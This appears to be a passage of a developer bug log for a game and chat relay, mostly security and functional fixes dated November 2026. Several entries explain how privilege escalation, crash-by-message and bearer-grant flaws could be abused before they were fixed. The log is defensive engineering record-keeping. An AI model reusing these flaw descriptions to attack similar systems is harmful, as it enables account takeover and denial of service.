- **Fix (2026-11-20)**: rusqlite 0.43.0 (libsqlite3-sys 0.40.0, bundled SQLite 3.54.1). r2d2_sqlite is gone: the relay's read pool keeps the generic r2d2 pool (which does not depend on rusqlite) with our own adapter, `ReadConnections` in src/relay/storage/pool.rs (opens the file read-only, sets busy_timeout, foreign_keys and query_only, and checks a connection on checkout by stepping `SELECT 1` where r2d2_sqlite ran an empty batch). So rusqlite now moves on its own. What the upgrade changed in our code: rusqlite 0.38 moved the u64 and usize conversions behind the `fallible_uint` switch (turned on: the same checked conversion 0.34 had built in), and registering a hook takes `&mut Connection`, so the upgrade's one transaction (`UpgradeTransaction`, BUG-230) now holds the writer mutably and every step of `Storage::open` reaches the connection through it. Checked and found nothing to change: rusqlite 0.35's refusal of a second statement in `execute` and `prepare` and 0.43's refusal of empty or comment-only SQL (every SQL literal under src/relay scanned: none holds two statements outside `execute_batch`, none is empty); 0.41's PRAGMA-name check (we set only foreign_keys and query_only by name); SQLite 3.50 to 3.54.1's release notes (no change to the file format, double-quoted string literals, foreign keys or PRAGMA defaults; the relay uses none of printf, format, quote, CAST AS TEXT, json_group_object, concat_ws or STRICT tables, whose output 3.50 to 3.54 changed; no column named rowid or oid is added, dropped or renamed); and the bundled build's compile flags, which differ only in SQLITE_ENABLE_MEMORY_MANAGEMENT (dropped by rusqlite 0.41; we never call sqlite3_release_memory or a heap limit). The live relay.db opens: SQLite reads every database file written since 3.0.0, none of the releases 3.50 to 3.54.1 states a file format change, and this upgrade adds no table or column, so BUG-046's ALTER-order rule is untouched.
- **Held by**: the Advisories workflow itself (`cargo audit` exits 1 on a known vulnerability), and `a_pooled_connection_has_the_writers_settings_and_passes_its_check` (pool.rs: the adapter's pragmas read back from SQLite through `with_read_conn`, and its checkout check), beside the pool's earlier tests (a pooled read sees the writer's rows, a pooled write fails as READONLY, the product's build gives up at its deadline) and `a_transaction_ended_early_lets_nothing_after_it_commit` (start.rs, the hook under the new borrow).

## BUG-335: switching Unlock on App Launch from Remember on this device to Quick PIN left the seed remembered (FIXED 2026-11-20, found 2026-11-20)

**Found by** the review of the Android key store branch (rung A1), which found it true on the desktop as well.
- **Symptom**: after choosing Remember on this device and then Quick PIN, the raw 32-byte seed stayed in the key store (Windows Credential Manager, the macOS Keychain or the Secret Service on a desktop; the sealed file and its key on a phone), so anyone who could read the key store still had the seed without the PIN. Settings showed Quick PIN, so the person believed the seed was gone. The unlock dialog's "Remember on this device" tick likewise left a Quick PIN's device key and blob behind.
- **Cause**: each switch cleared what it thought of by hand: "Always ask" cleared both slots (dropping any error with `let _`), Settings' Remember cleared the device key, and the PIN dialog cleared nothing.
- **Fix**: one function every switch goes through, on every platform: `auto_unlock::remember` (crates/humanity-core/src/auto_unlock.rs) keeps the new mode's secret and then forgets every other slot, reporting a slot it could not forget; `set_unlock_mode` (src/gui/widgets/passphrase_modal.rs) applies it to the app's state (the PIN blob kept only for the Quick PIN, the config saved) and Settings, the unlock dialog and the PIN dialog all call it. A failure is shown as a sentence by key (`unlock.stash_failed`, `unlock.forget_failed`), the details in the log.
- **Held by**: `switching_from_remember_to_quick_pin_forgets_the_seed` (auto_unlock.rs; on a stand-in desktop store and through the phone's file store, `platform::key_wrap::KeyFileStore` with a stand-in key store; seen red with `remember` doing what the PIN dialog did: "Remember -> Quick PIN left the seed in the store (MockStore)").
- **Second review (2026-11-20), before the fix merged**: a forget that failed was said, but its words promised a retry that did not exist (an Always ask already selected did nothing) and a restart lost it. Now Settings shows **Try again** beside the alert (`auto_unlock::forget_others`, no secret needed), choosing Always ask again retries too, and every start-up looks at the slots the saved mode does not use and forgets what they still hold, saying so in Settings when it still cannot (`auto_unlock::start_up`, its `leftovers`). On a phone a key that could not be deleted now leaves its file in place, so the next try sees it. Also fixed: switching to Always ask with no identity loaded was refused before anything was looked at (nothing to forget is not a failure); the unlock dialog's Remember tick that failed is said as a sentence (a notice and Settings' alert), not only a log line; "Skip (limited mode)" drops the Remember tick, and only the dialog's own unlock may remember, so a later Reveal recovery phrase never stores the seed unasked. Held by `switching_to_always_ask_with_no_identity_is_not_a_failure`, `start_up_forgets_another_modes_leftover_and_says_when_it_cannot` (auto_unlock.rs) and the four tests in `src/gui/widgets/passphrase_modal_tests.rs`, each seen red (their comments quote it).

## BUG-336: muting or soloing a part on the Music page left a genre's drum machine and its risers playing (FIXED 2026-11-20, found 2026-11-20)

**Found by** the Music page rung 2's meter test (`the_meters_follow_each_parts_real_level`, crates/humanity-music/src/tests_rung2.rs) on its first run: with the bass soloed and its fader 12 dB down, the bass's meter fell by a quarter but the rendered sound only to 0.985 of itself.
- **Symptom**: on electro swing (and every genre with a drum machine, a build's snare roll, risers or stingers), the Tune card's Mute on the drums left the kick, snare and hats playing, and a Solo (in the engine since rung 1, on the page since rung 2) silenced the eight roles but not those.
- **Cause**: the composer sends a genre's drum machine and build rolls as role 255 and its risers, stingers and swells as role 254, and `Tune::role_gain` and the score's sink touched only roles 0 to 7 ("Roles outside the eight ... are never touched"), so no fader, mute or solo reached them, and the role meters never counted them.
- **Fix (2026-11-20)**: `tune::part_of` puts role 255 in the drums (`percussion`) and 254 in the texture, for the gains, Mute and Solo, the meters and the MIDI and MEI exports.
- **Held by**: `solo_silences_the_other_parts_in_the_rendered_audio` (the bass soloed with its fader 12 dB down takes the WHOLE output down by a quarter; red with 254 and 255 in no part: 0.984) and `the_meters_follow_each_parts_real_level`, both in crates/humanity-music/src/tests_rung2.rs, and the page's `the_mixers_solo_silences_the_other_parts_in_what_plays`.

## BUG-337: Energy drained while the player slept, so every sleeper went under the fatigue line asleep (FIXED 2026-11-20, found 2026-11-20)

- **What**: the food system spent Energy on every game second, asleep or awake, though its own comment said "drains while awake". A night in bed passes 28,800 game seconds, so a sleeper lost 37.5 Energy during the night, went under 25 (fatigued) before waking, and was put back to full at waking (`sleep::tick`). Nothing on screen showed it (the night goes by in four real seconds), but anything reading Energy over a day did: the survival quest A Night's Sleep ("Keep your Energy at 25 or more for 2 days") could never finish for anyone who slept.
- **Found by**: the survival quests' soak (docs/design/quest-chains.md rung 1), reading Energy every 3 game hours: 88, 74, 62, 48, 34, then 20, 5 and 0 through the night after "You lie down in the Bed", then full at "woke rested at 06:40".
- **Fix**: `FoodSystem::tick` spends no Energy while `asleep` is set (crates/humanity-systems/src/food.rs). Waking still sets it to full.
- **Held by**: `the_survival_chains_finish_in_the_soak` (src/engine/frame_sim_tests.rs), which finishes A Night's Sleep only with the fix (seen red without it: rest_first stayed under way, the Energy readings above).

## BUG-338: the desktop's pages-first start held a page frame for seconds before Play, and Play's progress card stuttered (FIXED 2026-11-21, found 2026-11-21)

**Found by** `just verify-phone-start` on v0.1567.0 (release build, a hidden rig window, other agents compiling): page frames with nothing being built came 82.3 ms apart on average with a worst of 3,050.6 ms, beside the background build worst 174.6 ms, under Play's progress card worst 200.9 ms (529 ms on the builder's earlier run).
- **Symptom**: a few seconds after the window opened, the pages froze for up to three seconds on a busy PC; pressing Play, the progress card moved in jerks (frames up to 606 ms apart, one in ten over 100 ms).
- **Cause**: three, named by the long-gap lines once they carried each frame's longest stretches (the measurement itself had hidden the first: the frame's end was noted at its present, so the work after it read as "between frames", and a page frame's spans were thrown away):
  1. The boot frame's file work, after its present: the instruments' first read for Settings (every instrument definition, a look for each recording on disk, the music's library: 85 to 92 ms on a quiet PC) and the settings' save, whose atomic write flushes the file to the disk (395 ms in one run; seconds on a disk busy with other compiles). Not idling: a desktop draws every frame.
  2. Under Play, the build's threads on every core at normal priority (twenty pipeline compiles, the cloud noise's twelve workers, the bakes): the frame's thread lost its core in whatever it was doing, so the lines named a different stage each time (the present 100 to 214 ms, the egui paint 390 and 577 ms, the ECS 138 ms).
  3. Once a build, one page frame under Play's card froze for 440 to 940 ms (the long-gap lines: the egui uploads' submit 363 ms and the image's acquire 241 ms in one, the egui buffers' write 502 ms in another), and in every run it fell while the star sky's thread made the Milky Way glow's GPU memory (its texture, sixteen 8 MiB upload bands, the star points' buffer) beside the renderer's own build, when those creations crawled: the bands written in 3,908 ms, a 1.4 MB buffer made in 686 and 997 ms, against 47 to 102 ms and 22 ms once nothing else ran. wgpu makes every buffer and texture, the staging memory of each upload included, under one lock (wgpu-hal's DX12 memory allocator, held across the driver's call), so the frame's own small uploads waited behind each crawling creation. Ruled out on the way: the glow's one 128 MiB call (sent in 8 MiB bands, the stall stayed: the bands are kept, one big call holds the queue's locks for its whole copy); the worker's serial screen passes, the previous lead (built side by side, `renderer::world_build::EffectPasses`, the stall moved with them into the pipeline step: 849 and 440 ms in run 20261121-115841); and a gate closed at the pipeline step only (the play_during boot had no long gap, 0 of 270, but the desktop boot's star sky reached its memory during a slow first step, before the gate, and the stall came back at 391 ms, run 20261121-121459). Whether the driver or the busy processors made the creations crawl is not separated; the fix holds either way.
- **Fix (2026-11-21)**: (1) the instruments are read on their own thread the first time (`instrument_packs::ui::tick`), and the frame's settings saves go to one writer thread (`AppConfig::save_soon`, `config.rs` `save_order`: every save numbered, an older one never lands over a newer one, the exit waits); (2) every thread of the world's build stays off the first core of those the app may use (`renderer::world_build::build_thread`, one physical core on six or more processors), no priority lowered; (3) the compiles' gate (`renderer::world_build::compiles_running`, `wait_for_the_compiles`): `Worker::spawn` closes it on the frame before the worker or the star sky's thread exists, the renderer opens it once its pipelines are compiled, and the star sky decodes the glow meanwhile but makes its GPU memory only after (it waited 4.1 to 6.0 s and still finished 2 s before the world was ready); the six screen passes are built side by side (the step 0.3 to 0.8 s instead of 1.8 to 2.4 s). After (1) and (2), on the same busy PC (run 20261121-103629): before Play no long gap (worst 34.1 ms), beside the pages 2 long gaps in 369 frames, under the card 4 in 276 (2 to 10% before), the world ready after Play 10,222 ms (8,428 to 18,755 across this session's runs, set by how many compiles shared the PC). After (3) (run 20261121-122917, all six boots, PASS): the worst page frame under the card 127 ms (607 to 849 ms before), Play during the background build 120.1 ms (440), beside the pages 198.4 ms (214.3), before Play 41.3 ms; the world ready after Play 9,011 ms.
- **Held by**: `scripts/lib/phone-start-judge.js`, the rules "before Play, no stretch of a page frame over 100 ms" (red on v0.1567.0's run: "between frames 3037 ms; a gap of 3051 ms"), "while the world was built, at most 5% of the page frames 100 ms or more after the one before" (red: 19 of 188, 17 of 209) and "while the world was built, no page frame more than 300 ms after the one before" (red on runs 20261121-103629, -115841 and -121459: 606.8, 849.4, 440 and 390.9 ms), each broken in `scripts/tests/phone-start-judge.test.js`; `an_older_save_never_lands_over_a_newer_one` (config.rs), `laps_keep_a_page_frames_stretches_for_the_frame` (humanity-core frame_costs), `the_build_leaves_the_frame_its_first_core`, `a_big_upload_goes_up_in_bands_under_the_cap` and `the_preparation_waits_for_the_compiles_and_the_frame_never_does` (renderer/world_build.rs), `a_long_gap_names_the_longest_stretches_by_their_bare_names` (engine/world_prep.rs).

## BUG-339: a radish grower got nothing: a harvest smaller than one item was rounded away (FIXED 2026-11-21, found 2026-11-21)

- **What**: plants.csv gives each plant's season yield in items, and a harvest turned its fractional yield into whole items by probabilistic rounding (floor, plus one more with the fraction's probability). The average was right, but one radish tower cup picks 0.0079 to 0.0273 of a 300 g Radish (2.4 to 8.2 g), so a cup gave a Radish in about 1.6% of harvests and nothing in the rest: a player who grew and harvested radish got nothing. 25 crops' single plant gives under one item every time (oat, wheat, spelt, barley, lentil, chickpea, pea, radish, bean, soybean, rice, sunflower, garlic, echinacea, spinach, turnip, calendula, beet, carrot, valerian, parsnip, leek, saffron, flax, and the ornamental cherry blossom at 0), and a picked crop's single pick is a share of its season.
- **Found by**: the survival quests agent (docs/design/quest-chains.md rung 1), 2026-11-21.
- **Fix**: the data stays true (no inflated yields, no item shrunk to hide it). Every harvest's fractional yield goes into the player's harvest basket (crates/humanity-systems/src/farming/basket.rs, a component on the player, one remainder per harvest item, saved in `WorldSave::harvest_basket`), which hands over the whole items and keeps the rest for the next harvest of the same produce; each harvest press says what it picked and what is kept ("Picked 4.2 g of radish, short of a whole one (300 g): 112 g is kept toward it"). A picked crop's per-plant carry and its last pick's rounding went the same way (`CropPicking::carry` removed).
- **Held by**: `a_harvest_under_one_item_is_kept_until_the_grams_make_one` and `a_harvest_of_several_items_gives_whole_items_and_keeps_the_rest` (crates/humanity-systems/src/farming/basket_tests.rs; red on the rounding code: "kept 0"), and `the_harvest_basket_survives_a_save_and_a_load` (src/save_load_farm_tests.rs; red with the save not writing the basket).

## BUG-340: text cut by bytes panicked when the cut fell inside a character, so any server, and any person, could crash the desktop app (and the relay) with one message (FIXED 2026-11-21, found 2026-11-21)

- **What**: Rust panics when a `&str` is sliced at a byte that is not a character boundary. Cuts like `&card.key[..12.min(card.key.len())]` look careful (they mind the length) but count bytes, so when byte 12 falls inside an accented letter, a CJK character or an emoji, the thread panics; a bare `&key[..8]` also panics on text shorter than 8 bytes. The key cards handler (`src/engine/key_cards.rs`) did this on a card that FAILED its check, so on whatever a server sent, on the main frame thread with no catch (called from `frame_ws_poll.rs` and `bg_connections.rs`): any connected server could crash the desktop app with one frame, again on every reconnect. About 190 such cuts were in src/ and crates/, about 50 of them on text from a server or another person. On the desktop: the sender of a sealed friendship pass that failed its check (`engine/dm.rs`), a contact request's sender (`engine/reach.rs`), a server frame's sender and a departed member's key (`frame_ws_poll.rs`), group authors (`chat/p2p_groups.rs`), household keys, a file offer's id in a file name (`engine/file_transfer.rs`), a received note's id (`net/dm_store.rs`), a role colour from the server (read two bytes at a time in `chat.rs` and `server_settings.rs`), market sellers and reviewers, ban lists and members, federation peers, call and trade partners, a wallet transaction's signature from the RPC service. On the relay: a malformed message's raw text in the warning (`relay.rs`), a status text, a pinned message's content, a stream offer's target (also too short), a sign-up's key at the per-IP cap, an account export's key, a TURN nonce (`call_credentials.rs`).
- **Found by**: a review of the key cards handler (2026-11-21), then `clippy::string_slice` over the workspace (885 string slices, 206 of them cut at a counted position) and a read of each.
- **Fix**: one helper, `humanity_core::text` (`prefix`, `suffix` by characters; `prefix_bytes`, `suffix_bytes` for a limit in bytes, cut back to a boundary; `clip` and `ends` for the short form of a key), never panicking; every counted cut moved to it. A cut after a prefix the code checked is now `&s["dm:".len()..]` or a `strip_prefix`; a reviewed byte cut on ASCII is `s.get(a..b)` (never panics) or carries `text-cut-ok:`; the hex readers read the whole colour at once or check for ASCII first, the TURN nonce is split with `split_at_checked`, the legacy key with `hex::decode`; the hand-written boundary walks (`frame_ws_poll::clip`, the MCP tool's cut) use the helper.
- **Held by**: `tests/text_cut_lint.rs` (in `just lints`), which fails on a new count-shaped byte cut of text in src/ or crates/ (seen red on the tree before the fix: 184 places); `a_refused_card_with_a_multibyte_key_does_not_crash` (`src/engine/key_cards_tests.rs`; seen red before the fix: "byte index 12 is not a char boundary; it is inside 'é' (bytes 11..13)"); the helper's own tests in `crates/humanity-core/src/text.rs`, every cut position of text with characters of 1 to 4 bytes.

## BUG-341: the main screen's Skills section never showed practice quality's words (why the last practice gave what it gave, the guide, a teacher near) (FIXED 2026-11-21, found 2026-11-21)

- **What**: `engine/practice_view.rs` wrote each skill's practice words into the rows only while `page_drawn(main, framed, GuiPage::Profile)` held. The main screen never draws the Profile page past its first frame: `frame_ui_run.rs` turns it into the Real page (its alias), and the Skills section is the Real page on its "skills" section. So on the main screen the rows were built every frame with those fields empty and nothing filled them: only a wall screen showing the Profile page (the bedroom's standing mirror) ever had the words, and the snapshot, which fills them by hand, looked right.
- **Found by**: the skills mirror rework (2026-11-21), reading every reader of `GuiState::skills` to build the rows only on frames that draw one.
- **Fix**: one rule for "the skill sheet is drawn", `engine::skills_mirror::sheet_drawn` (the main screen's Real or Profile page on the "skills" section, a wall screen's Profile page on its Skills section, a wall screen's Real page on the "skills" section), used by practice_view.rs and by the skills mirror itself.
- **Held by**: `the_readers_are_the_skill_sheet_and_the_crafting_page` (`src/engine/skills_mirror_tests.rs`; seen red against the old rule: "the main screen's Real page on its Skills section").

## BUG-342: Fry Egg and Make Pancakes make bread (OPEN, found 2026-11-21)

- **What**: `data/recipes.csv` `cook_fried_egg` (2 eggs and cooking oil) outputs `bread_0:1`, and `cook_pancake` (flour, 2 eggs, milk) outputs `bread_0:3`: no fried-egg or pancake item exists, so both make loaves. The eaten food is bread's, not the egg's or the batter's.
- **Found by**: cooking rung 1 (2026-11-21), deciding every stove and oven recipe as a dish or not (`data/food_system.ron` `not_dishes`).
- **Fix (to do)**: an `egg_fried_0` and a `pancake_0` item, each with a nutrition profile from USDA (SR Legacy "Egg, whole, cooked, fried"; a pancake row), portions in `data/food/item_profiles.ron`, the recipes making them, and both moved from `not_dishes` to `dishes` (fried; class eggs and dough).
- **Held by**: `every_stove_and_oven_recipe_is_decided` (`crates/humanity-systems/src/cooking_tests.rs`) keeps both listed until fixed.

## BUG-343: once a written piece was chosen, composed music never came back: a genre or mood card changed nothing heard, and Listen's 20 seconds returned to the written piece (FIXED 2026-11-21, found 2026-11-21)

- **What**: the operator, on v0.1568.0: "I can't seem to play the procedural music any more. I can click play 20 seconds but, then it seems to switch back to the sheet music." A written piece chosen on the Written music list stays the person's choice in their settings (`MusicSettings::written`), and the score plays it in place of composed music whoever chooses the rest (`music::chosen`). Only two things cleared it: Stop on that piece in the Written music list, and Play again on a composed piece in the pieces heard. A click on a genre card set only the genre (`explore.rs`: `if clicked && !chosen { sh.genre = ... }`), a mood card only the mood, a seed only the seed, an opened favourite or a pasted share code only the composed choice, so the written piece kept playing; and a card's Listen is an audition, which by design returns to what played before it: the written piece. Nothing on the Explore or Listen tabs said how to go back.
- **Found by**: the operator, playing v0.1568.0 (2026-11-21).
- **Fix (2026-11-21)**: one rule, `music::back_to_composed` (clears the written choice, so composed music takes over at the next bar), called by every choice of composed music: a genre or a mood card, chosen or not (`explore.rs`); a change of genre, mood or seed through the page's controls (`music::apply`: the seed row, Previous and Next on a composed piece, a piece heard again; a change of the mixer is not one, since it mixes the written piece too); an opened favourite or a pasted code (`music::open_favourite`); What plays' Let the game choose and Play my choice (`controls.rs`). While a written piece is the choice, the Now playing strip shows **Back to composed music** beside its title (`strip.rs`, words by key with a hint saying what it does), the Listen tab says which kind of music is the person's (`music::kind_words`: "Kind of music: written. Ode to Joy plays the same notes every time." with how to hear composed music again, or "Kind of music: composed..." with its genre and mood, `view.rs`), and Explore says its cards play composed music again. The 20-second audition is unchanged: it still returns to exactly what played, the written piece included. The keys follow what plays as before (N and P the next written piece or the next seed, L only for composed music). The website plays no music and has no strip, so it needed no change.
- **Held by**: `with_a_written_piece_playing_a_genre_card_plays_composed_music`, `..._a_mood_card_plays_composed_music`, `..._the_strips_back_control_plays_composed_music` and `an_audition_over_a_written_piece_goes_back_to_it` (`src/engine/music_tests_back.rs`: the real page drawn over a runtime playing Ode to Joy, the click's settings handed to the runtime, and what the RUNTIME then plays read from its readout), and `the_page_says_which_kind_of_music_plays_and_the_keys_follow_it` (`src/gui/pages/music/tests_back.rs`). Each was seen red, the evidence in its comment.

## BUG-344: a household's figures counted the ship's machines as its own, so the family home's food loop counted the Commons garden and the one-person homestead could not draw the ship's pods (FIXED 2026-11-21, found 2026-11-21)

- **What**: every household file merges the ship's own machine rows (data/machines/ship.ron: the Commons' gardens, fish tank and humidifiers, General Services' and Cabin Block A's pods), and every household figure added up every row in the merged layout: the food it grows (`MachineHome::grown_kcal_per_day`), the power, water and data meters (`utility_meters`, so each loop's live line and the Energy gauge), the grow-light meter and the buildability report's power circuit. So the family home's Food loop counted the Commons garden's 1,110 kcal a day as its own (6,000 kcal, 91%, where its own machines grow 4,890, 74%), its Energy loop charged the Commons' loads (24.0 kWh a day where its own draw 21.8), and its battery bank powered three of the ship's machines through wires of its own. The one-person homestead (home_solo.ron) could not merge the ship's rows at all without the Commons closing its food loop and asking its battery for power, so its world drew none of the ship's pods and its death screen said so under General Services. In the live sim a cabin's unwired Commons loads were tapped and metered as the player's home.
- **Found by**: the arrival follow-ups (b8e44cddf, 2026-11-21), linking home_solo.ron to ship.ron broke nine tests. The operator, asked "Should a household's figures count only its own machines? I recommend yes, with the ship's machines shown as the ship's.": "Yes".
- **Fix (2026-11-21)**: each row knows whose it is (`crates/humanity-ship/src/machines/owner.rs`, `MachineHome::owner_of`: a row in a ship zone of a layout that links the ship's file is the ship's, the rule the save splits the files by), and every household figure counts only the household's own rows; the ship's are counted as the ship's (`ship_share`) and shown apart on the Home page and under the Construction page's meters (`src/gui/pages/home_whose.rs`, `home.whose_*`). The family home's three Commons wires are gone; the live sim taps an island of only the ship's machines as the ship's (`ship_power::SHIP_MACHINES`, fed in either Ship life support mode, left out of the household's Live power card) and marks the ship's machines' entities `ShipMachine` (left out of the Live water card). home_solo.ron links ship.ron, its own composter and wall screen renamed `composter_small` and `wall_screen_small`, its tent humidifier and CO2 fan given the ship's definitions; the death screen's not-drawn note, `wake::drawn_here` and the side read of ship.ron in `places_for` are gone. The family home's loop words carry the honest figures.
- **Held by**: `a_households_meters_count_only_its_own_machines_and_the_ships_are_the_ships` (`crates/humanity-ship/src/machines.rs`), `a_households_food_loop_excludes_the_commons_garden` (`crates/humanity-systems/src/grow_machines.rs`), `the_ships_machines_appear_as_the_ships` (`src/gui/pages/home_whose.rs`), `every_household_draws_the_ships_pods` (`crates/humanity-ship/src/respawners_tests.rs`), `every_place_the_death_screen_offers_is_a_pod_the_world_draws` (`src/engine/wake_tests.rs`), `the_household_machines_charge_their_sourced_daily_energy` at the new figures, and verify-respawn's `solo_draws_the_general_services_pod`. Each was seen red, the evidence in its comment.

## BUG-345: the owner's linked device became a second owner, which stopped hide and keep (FIXED 2026-11-20, found 2026-11-20)

**Found by** the owner role agent (docs/design/hide-and-keep.md, "How the owner role is set"), reading every path that writes `user_roles`.
- **Symptom**: linking a new device from the owner's account (a link code redeemed) copied the role `owner` onto the new device's key. Two keys then held the role, so every hide and keep was refused ("More than one key holds this server's owner role"), and held copies sealed to the owner's card could be asked for by a key that cannot open them.
- **Cause**: `redeem_link_code` (src/relay/storage/messages.rs) copied the creator's role to the linked device whatever it was, and `owner` was simply another role string.
- **Fix**: the owner's linked device gets `admin`, never `owner`; `set_role` now refuses to grant `owner` or to change the owner's row at all (storage/owner.rs's guard), so no other path can make a second owner either.
- **Held by**: `nobody_can_remove_demote_ban_mute_kick_or_game_ban_the_owner` (src/relay/handlers/owner_tests.rs: "the owner's linked device is an admin", "and the owner is still one key").

## BUG-346: an admin could read the owner claim code through the data-file routes and make themselves the owner (FIXED 2026-11-20, found 2026-11-20)

**Found by** the owner role agent, while moving the claim code from "first admin" to "owner".
- **Symptom**: the data-file routes (`POST /api/data-files`, `/api/data-files/read`) list and read `data/` for any of the server's admins. `data/owner-claim-code.txt` is a `.txt` file there, so an admin could read the claim code in the app and claim the owner role, which receives every held copy. (Before the claim made its bearer the owner it made them an admin, which an admin already was.)
- **Cause**: BUG-206 made the routes admin-only, which was enough while the code granted only admin.
- **Fix**: src/relay/storage/data_files.rs `SERVER_ONLY`: the claim code file is never listed, read or written through the routes, for anyone; the code stays in the server's log and on the server machine.
- **Held by**: `only_an_admin_with_a_signature_may_list_or_read_the_data_folder` (src/relay/features.rs): an admin does not see it listed and cannot read it, the code nowhere in the answer; seen red with the refusal left out (the admin read it, 200).

## BUG-347: a held item's download grant worked for anyone who had it, so an admin successor could open the owner's export unlogged (FIXED 2026-11-20, found 2026-11-20)

**Found by** the adversarial review of the owner branch (finding 1, HIGH).
- **Symptom**: every admin's Held copies list carried each held action's full signed object, the owner's held_export and held_restore included, and the download route `GET /api/held/{id}/{part}?grant=` took that object's id as its only proof. Parts are sealed to the owner and the successor, so an admin successor (or anyone an admin passed the id to) could fetch and open every part within the ten minutes, and nothing was logged. The data-file routes also listed `data/held` folder names.
- **Cause**: the grant was a bearer token: the part routes (export, restore, re-seal) never asked who was calling.
- **Fix**: every held part route takes a signed caller (core held_seal `caller_purpose`, headers `x-hos-held-key`, `x-hos-held-time`, `x-hos-held-sig`: Dilithium3 over `held_<route>:<grant>:<id>:<part>:<offset>` and the time, replays refused) and serves the part only to the key the grant belongs to (src/relay/handlers/held.rs `signed_caller`, `granted_item`); the list sends non-owners a summary with no signed object; `data/held` is refused by the data-file routes. Both apps sign: the desktop's src/net/held.rs `Caller`, the website's web/chat/chat-held.js `callerHeaders` (Export, Restore, now sent in signed pieces of at most 768 KiB, and the owner's re-seal).
- **Held by**: `a_part_route_knows_its_caller_only_by_their_signature` and `every_held_action_is_signed_recorded_and_checkable` (src/relay/handlers/held_tests.rs: "an admin with the grant gets nothing", seen red with the caller check taken out), held_restore_tests' finding-1 case, scripts/tests/held-chat-web.test.js (export and restore against a fake relay that refuses unsigned requests; seen red before `callerHeaders`), and the caller lines of scripts/tests/fixtures/held-owner-v1.json, checked by core and by held-web.test.js.

## BUG-348: the website's re-seal sealed every held copy to whoever the relay named (FIXED 2026-11-20, found 2026-11-20)

**Found by** the adversarial review of the owner branch (finding 2, HIGH).
- **Symptom**: web/chat/chat-owner.js checked only the grant of the relay's `owner_change_ready` and sealed each part to the recipients it listed, so a dishonest relay could add a key of its own to a handover, or replace the new owner; a key card never seen before was taken on first use. docs/design/hide-and-keep.md claimed the desktop's check had a website twin.
- **Cause**: the desktop's `check_ready` (src/net/owner.rs) was never ported.
- **Fix**: chat-owner.js `checkReady` and `expectedRecipients`: the recipients must equal what the signed action implies (the target, plus the current successor as signed, in slot order), refused with the desktop's words (owner.ready_mismatch, owner.recipients_mismatch) and the change cancelled before anything is opened; `pinAllows` reads the pins as the desktop does.
- **Held by**: scripts/tests/owner-chat-web.test.js, the reviewer's own two answers ([Bea, Cal] and [Cal] for a handover signed to Bea): refused, nothing sealed (seen red before `checkReady`: both were sealed and finished).

## BUG-349: a link code redeemed onto the owner's key overwrote the owner's role (FIXED 2026-11-20, found 2026-11-20)

**Found by** the adversarial review of the owner branch (finding 3, HIGH; BUG-345's other side).
- **Symptom**: redeeming a device-link code wrote the code maker's role onto the redeeming key with `ON CONFLICT(public_key) DO UPDATE SET role = ?2` and no owner guard, and `/link` has no role gate, so the owner redeeming any code (the website's "Link this device with a code" keeps the browser's key) lost the owner role, and the server had no owner.
- **Cause**: several raw SQL writes to the role column, only one of them guarded.
- **Fix**: src/relay/storage/owner.rs `write_role_in`, the one guarded write of a role that is not a claim or a handover (canonical role, the owner refused, the owner's row never changed), used by `set_role` and the link redeem; `upsert_role` refuses owner keys; the account erase keeps the floor.
- **Held by**: `a_link_code_redeemed_by_the_owner_keeps_the_owner` (src/relay/handlers/role_commands_tests.rs; seen red with the redeem's raw write as reviewed: "the owner survives" failed, left "verified").

## BUG-350: one key's wrong guesses could stop the owner claim for everyone, the right code included (FIXED 2026-11-20, found 2026-11-20)

**Found by** the adversarial review of the owner branch (finding 4, MEDIUM).
- **Symptom**: the claim checked the server-wide miss window before comparing the code, and the per-connection count reset on reconnect, so one key reconnecting and guessing kept the window full and the real code was refused.
- **Cause**: the limit was applied before the compare.
- **Fix**: src/relay/handlers/owner.rs: the code is always compared (in constant time) and a correct code always claims; limits count wrong guesses only, per key (`ClaimMisses`, surviving reconnects) and per connection. docs/design/hide-and-keep.md says what an attacker can and cannot do.
- **Held by**: `wrong_codes_are_counted_but_never_stop_the_right_code` and `the_right_code_claims_after_ones_own_wrong_tries` (src/relay/handlers/owner_tests.rs; seen red with the branch's order put back).

## BUG-351: re-sealed parts the relay could not check replaced every original, so well-formed garbage destroyed the held copies (FIXED 2026-11-20, found 2026-11-20)

**Found by** the adversarial review of the owner branch (finding 5, MEDIUM).
- **Symptom**: an owner change checked each re-sealed part's magic, recipient count and size only, then deleted the originals: correctly sized garbage (a sealing bug, or an owner who wanted the copies gone) left no copy anyone could open while the log said the change went through.
- **Cause**: the relay cannot open a re-sealed part, and nobody who could was asked.
- **Fix**: two phases (src/relay/handlers/owner.rs, owner_accept.rs). The finish changes nothing; each RECIPIENT of the new seal gets `owner_change_check`, fetches every new part signed (`GET /api/held/{id}/{part}/resealed`), opens and checks it against the package's list of files (core held_seal `check_resealed_package`) and signs `owner_change_accept` (target_kind object, reason `checked <digest>`, core `acceptance_digest`); the relay compares the digest with the one it works out from the restore plans. Only then are the copies swapped and the originals deleted; a decline, a mismatch or 60 minutes without every acceptance rolls back. Both apps answer: the desktop's Server Settings Overview (src/engine/owner.rs `on_check`), the website's chat line with Check and accept and Decline (web/chat/chat-owner.js, the twins in web/shared/held-seal.js); the owner's own copy in a change it started is checked at once.
- **Held by**: `a_change_with_one_bad_part_changes_nothing` (src/relay/handlers/owner_tests.rs; seen red with the finish swapping at once), core `a_recipient_checks_every_resealed_part_against_the_list_of_files` and `held_owner_fixture_rust_and_the_website_agree`, scripts/tests/held-web.test.js (the website's check and digest against the fixture; garbage, another file, a third key, a wrong count) and owner-chat-web.test.js (the recipient's accept and declines; seen red before the handler and against five breaks).

## BUG-352: `/claim <code>` typed with a direct message or group open was sent to those people (FIXED 2026-11-20, found 2026-11-20)

**Found by** the adversarial review of the owner branch (finding 6, MEDIUM).
- **Symptom**: the claim code makes its bearer the owner, but both apps intercepted only the bare `/claim`: on the website chat-ui.js routed `/claim <code>` through sendComposedContent to the DM partner, and chat-groups-p2p.js's composer posted it to the group; the desktop's `send_composed_content` did the same.
- **Cause**: the command check came after the routing.
- **Fix**: any line whose first word is /claim, in any case, goes to the server alone as `owner_claim` with `typed: true` before any routing: the desktop's src/gui/pages/chat.rs `send_composed_content` (net/owner.rs `typed_claim`), the website's app.js `takeTypedClaim`, asked first by chat-ui.js's composer, sendComposedContent, the group composer and app.js's sendMessage. The relay answers a typed claim in the chat too.
